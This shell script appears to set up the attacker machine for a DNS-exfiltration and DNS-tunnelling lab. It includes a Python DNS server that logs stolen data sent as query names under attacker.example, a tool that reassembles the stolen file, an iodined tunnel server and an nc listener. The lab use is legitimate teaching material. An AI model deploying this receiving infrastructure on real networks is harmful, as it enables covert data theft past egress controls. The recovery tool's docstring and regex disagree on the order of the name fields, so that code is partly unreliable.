# attacker: a machine on the internet the office doesn't control. It owns attacker.example and uses
# two subdomains: iodined terminates the IP-over-DNS tunnel on t.attacker.example, and a small logging
# server (dns-sink, ours) is authoritative for the rest and records every exfiltration query under
# x.attacker.example so the stolen file can be reassembled. Two addresses keep the two servers off
# each other's port 53.
set -e
ip addr add 203.0.113.10/24 dev eth1
ip addr add 203.0.113.11/24 dev eth1
ip route del default 2>/dev/null || true
ip route add default via 203.0.113.1
sysctl -qw net.ipv6.conf.all.disable_ipv6=1 2>/dev/null || true
mkdir -p /var/log

# dns-sink (ours): authoritative for attacker.example on 203.0.113.10; logs x.attacker.example queries.
cat > /usr/local/bin/dns-sink <<'SINK'
#!/usr/bin/env python3
"""dns-sink (the attacker's logging authoritative server). It answers for attacker.example, and for
every query under x.attacker.example it records the query name in /var/log/dns-sink.log: those names
are the exfiltrated file. attacker-recover reassembles it. www/ns return an address so normal lookups
work. This is the attacker's side; it is here so you can see what leaves the office."""
import socket, struct, sys

LOG = "/var/log/dns-sink.log"
A_RECORDS = {"www.attacker.example": "203.0.113.10", "ns.attacker.example": "203.0.113.10",
             "attacker.example": "203.0.113.10"}


def parse_name(data, off):
    labels = []
    while True:
        n = data[off]; off += 1
        if n == 0:
            break
        labels.append(data[off:off + n].decode("latin1")); off += n
    return ".".join(labels), off


def main():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.bind(("203.0.113.10", 53))
    log = open(LOG, "a", buffering=1)
    while True:
        try:
            pkt, src = s.recvfrom(4096)
        except OSError:
            continue
        if len(pkt) < 12:
            continue
        tid = pkt[:2]
        qname, off = parse_name(pkt, 12)
        qtype, qclass = struct.unpack(">HH", pkt[off:off + 4]); off += 4
        name = qname.lower()
        if name.endswith("x.attacker.example"):
            log.write(name + "\n")
        q = pkt[12:off]
        header = tid + struct.pack(">HHHHH", 0x8400, 1, 1, 0, 0)  # QR+AA, 1 question, 1 answer
        ip = A_RECORDS.get(name, "203.0.113.10")
        if qtype == 16:  # TXT -> short "ok"
            rdata = b"\x02ok"
            ans = b"\xc0\x0c" + struct.pack(">HHIH", 16, 1, 30, len(rdata)) + rdata
        else:            # anything else -> an A record
            ans = b"\xc0\x0c" + struct.pack(">HHIH", 1, 1, 30, 4) + socket.inet_aton(ip)
        try:
            s.sendto(header + q + ans, src)
        except OSError:
            pass


if __name__ == "__main__":
    main()
SINK
chmod 755 /usr/local/bin/dns-sink
: > /var/log/dns-sink.log
python3 /usr/local/bin/dns-sink >/var/log/dns-sink.err 2>&1 &

# attacker-recover (ours): rebuild the exfiltrated file from what dns-sink logged.
cat > /usr/local/bin/attacker-recover <<'REC'
#!/usr/bin/env python3
"""attacker-recover: reassemble the file the office host exfiltrated, from the names dns-sink logged.
Each name is <seq>.<base32 chunk>.x.attacker.example; sort by seq, join the chunks, base32-decode."""
import base64, re, sys
LOG = "/var/log/dns-sink.log"
chunks = {}
for line in open(LOG, errors="replace"):
    m = re.match(r"([a-z2-7]+)\.(\d+)\.x\.attacker\.example", line.strip(), re.I)
    if m:
        chunks[int(m.group(2))] = m.group(1).upper()
if not chunks:
    print("nothing captured yet"); sys.exit(0)
b32 = "".join(chunks[i] for i in sorted(chunks))
b32 += "=" * ((8 - len(b32) % 8) % 8)
try:
    data = base64.b32decode(b32)
    print(base64.b64decode(data).decode("utf-8", "replace"))
except Exception as e:
    print("partial/garbled:", e)
REC
chmod 755 /usr/local/bin/attacker-recover

# iodined: the DNS tunnel server for t.attacker.example, on its own address. 172.16.0.1 is its end of
# the tunnel; clients get 172.16.0.2+. -c skips per-client IP checks; the password is a lab test secret.
iodined -P tunnelpass -c -p 53 -l 203.0.113.11 172.16.0.1 t.attacker.example >/var/log/iodined.log 2>&1 &

# A service the office host reaches once the tunnel is up, to show any traffic can leave over DNS.
( while true; do printf 'tunnel-ok: you reached the attacker over DNS\n' | nc -l -p 4444 -w 2 >/dev/null 2>&1 || sleep 0.2; done ) &
echo attacker ready
